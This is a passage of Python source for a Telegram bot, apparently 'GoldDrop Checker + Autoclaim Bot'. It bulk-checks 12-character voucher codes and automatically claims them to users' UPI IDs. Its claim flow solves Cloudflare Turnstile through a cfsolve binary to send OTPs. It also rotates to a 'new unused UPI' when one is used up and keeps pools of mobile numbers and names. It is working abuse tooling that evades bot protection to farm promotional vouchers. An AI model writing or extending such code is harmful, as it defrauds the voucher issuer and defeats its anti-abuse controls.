        )
        return

    if txt == "Autoclaim":
        _close_claim_session(uid, "autoclaim_menu")
        upis = get_user_upis(uid)
        bot.send_message(
            message.chat.id,
            f"<b>Autoclaim Menu</b>\nSaved UPIs: <b>{len(upis)}/{MAX_USER_UPIS}</b>\n\nUPI save karne ke liye <b>Set UPI</b> tap karein (ya seedha UPI ID bhej dein), aur claim ke liye <b>Claim</b> tap karein.",
            reply_markup=autoclaim_menu_kb(),
        )
        return

    if txt == "Set UPI":
        _set_state(uid, "set_upi")
        cur = get_user_upis(uid)
        cur_txt = "\n".join(f"{i}. <code>{html.escape(u)}</code>" for i, u in enumerate(cur, 1)) or "<i>Koi UPI set nahi hai</i>"
        bot.send_message(
            message.chat.id,
            f"Maximum <b>{MAX_USER_UPIS}</b> UPI IDs bhejein (har line mein ek UPI):\n\n<b>Current UPIs:</b>\n{cur_txt}",
        )
        return

    if txt == "Claim":
        upis = get_user_upis(uid)
        if not upis:
            _set_state(uid, "set_upi")
            bot.send_message(
                message.chat.id,
                f"Pehle kam se kam 1 UPI ID set karein (max {MAX_USER_UPIS}, har line mein ek):",
            )
            return
        saved_valid = get_user_valid_codes(uid)
        _set_state(uid, "claim_voucher", {"session": None, "st_otp_time": "34", "voucher": None})
        extra = ""
        if saved_valid:
            extra = f"\n\n💡 Aapke <code>valid.txt</code> mein pehla code: <code>{html.escape(saved_valid[0])}</code> (ise use karna hai toh <code>use</code> likhein ya 12-char code bhejein)"
        bot.send_message(message.chat.id, f"Claim karne ke liye 12-char valid voucher code bhejein:{extra}")
        return

    state = _get_state(uid)
    mode = state.get("mode")

    if mode == "set_upi":
        _save_upi_lines_and_reply(message.chat.id, uid, txt)
        return

    if mode == "autoclaim_menu" and is_valid_upi_format(txt.splitlines()[0].strip() if txt.splitlines() else ""):
        _save_upi_lines_and_reply(message.chat.id, uid, txt)
        return

    if mode == "claim_voucher":
        if txt.lower() == "use":
            saved_valid = get_user_valid_codes(uid)
            if not saved_valid:
                bot.send_message(message.chat.id, "Aapke <code>valid.txt</code> mein koi code nahi hai. 12-char voucher code bhejein:")
                return
            chosen_code = saved_valid[0]
        else:
            extracted = extract_codes_flexible(txt)
            chosen_code = extracted[0] if extracted else txt.strip().upper()

        if not is_valid_12char_voucher(chosen_code):
            bot.send_message(message.chat.id, "Sahi 12-digit alphanumeric voucher code bhejein (jaise <code>AJNR4D6CM7GG</code>):")
            return

        _set_state(uid, "claim_mobile", {"voucher": chosen_code, "session": None, "st_otp_time": "34"})
        bot.send_message(message.chat.id, f"🎟 Code: <code>{html.escape(chosen_code)}</code>\nApna 10-digit mobile number bhejein:")
        return

    if mode == "claim_mobile":
        mob = re.sub(r"\D", "", txt)
        if mob.startswith("91") and len(mob) == 12:
            mob = mob[2:]
        if not re.fullmatch(r"[6-9]\d{9}", mob):
            bot.send_message(message.chat.id, "Sahi 10-digit mobile number bhejein:")
            return

        claim_voucher = state.get("claim", {}).get("voucher")
        if not claim_voucher:
            _set_state(uid, "claim_voucher", {"session": None, "st_otp_time": "34"})
            bot.send_message(message.chat.id, "Pehle claim karne ke liye 12-char voucher code bhejein:")
            return

        wait_m = bot.send_message(message.chat.id, "⏳ Turnstile solve karke OTP bheja ja raha hai...")

        def _send_otp_worker():
            sess, err = send_otp_for_claim(claim_voucher, mob)
            if not sess:
                _close_claim_session(uid, "autoclaim_menu")
                bot.send_message(message.chat.id, f"❌ {html.escape(err or 'OTP send failed')}", reply_markup=autoclaim_menu_kb())
                return
            _set_state(uid, "claim_otp", {"voucher": claim_voucher, "mobile": mob, "session": sess, "st_otp_time": "34"})
            _start_background_booking_presolve(uid)
            try:
                bot.delete_message(message.chat.id, wait_m.message_id)
            except Exception:
                pass
            bot.send_message(message.chat.id, f"📩 OTP bhej diya gaya hai ({mob}). OTP enter karein:")

        orchestrator_pool.submit(_send_otp_worker)
        return

    if mode == "claim_otp":
        otp = re.sub(r"\D", "", txt)
        if not re.fullmatch(r"\d{4,8}", otp):
            bot.send_message(message.chat.id, "Valid OTP numbers bhejein:")
            return

        claim_state = state.get("claim", {})
        sess = claim_state.get("session")
        if not sess:
            _close_claim_session(uid, "autoclaim_menu")
            bot.send_message(message.chat.id, "Session expire ho gaya. Dubara <b>Claim</b> tap karein.", reply_markup=autoclaim_menu_kb())
            return

        wait_m = bot.send_message(message.chat.id, "⏳ OTP verify karke claim process chal raha hai...")

        def _verify_and_claim_worker():
            ok, st_otp_time, err = verify_otp_and_get_booking(sess, otp)
            try:
                bot.delete_message(message.chat.id, wait_m.message_id)
            except Exception:
                pass
            if not ok:
                _close_claim_session(uid, "autoclaim_menu")
                bot.send_message(message.chat.id, f"❌ {html.escape(err or 'OTP verification failed')}", reply_markup=autoclaim_menu_kb())
                return
            claim_state["st_otp_time"] = st_otp_time
            _process_claim_with_available_upis(message.chat.id, uid, claim_state)

        orchestrator_pool.submit(_verify_and_claim_worker)
        return

    if mode == "claim_new_upi":
        new_upi = txt.strip()
        if not is_valid_upi_format(new_upi):
            bot.send_message(message.chat.id, "Send your new unused UPI")
            return

        save_user_upis(uid, [new_upi], append_existing=True)

        claim_state = state.get("claim", {})
        if not claim_state.get("session"):
            _set_state(uid, "autoclaim_menu")
            bot.send_message(message.chat.id, f"✅ UPI <code>{html.escape(new_upi)}</code> save ho gayi.", reply_markup=autoclaim_menu_kb())
            return

        wait_m = bot.send_message(message.chat.id, "⏳ Naye UPI se claim try kiya ja raha hai...")

        def _retry_new_upi_worker():
            try:
                bot.delete_message(message.chat.id, wait_m.message_id)
            except Exception:
                pass
            _process_claim_with_available_upis(message.chat.id, uid, claim_state)

        orchestrator_pool.submit(_retry_new_upi_worker)
        return

    codes = extract_codes_flexible(txt)
    if codes:
        _enqueue_codes_debounced(message.chat.id, uid, message.from_user.username, codes)
    else:
        bot.send_message(message.chat.id, "<b>Check Codes</b> ya <b>Autoclaim</b> chunein.", reply_markup=main_menu_kb(uid))


def main():
    resolved = _resolve_cfsolve_bin()
    print(f"[cfsolve] binary: {resolved or 'NOT FOUND'}", flush=True)
    print(f"[parallel] workers={PARALLEL_COUPONS} cfsolve_concurrency={CFSOLVE_CONCURRENCY} presolve={PRESOLVE_POOL_SIZE}", flush=True)
    print(f"[mobiles] {len(MOBILES_POOL)} mobiles in pool", flush=True)
    print(f"[names] {len(NAMES_POOL)} names in pool", flush=True)
    threading.Thread(target=_idle_presolve_loop, daemon=True, name="idle-presolve").start()
    print("GoldDrop Checker + Autoclaim Bot Running...", flush=True)
    bot.infinity_polling(skip_pending=True, timeout=30)


if __name__ == "__main__":
    main()
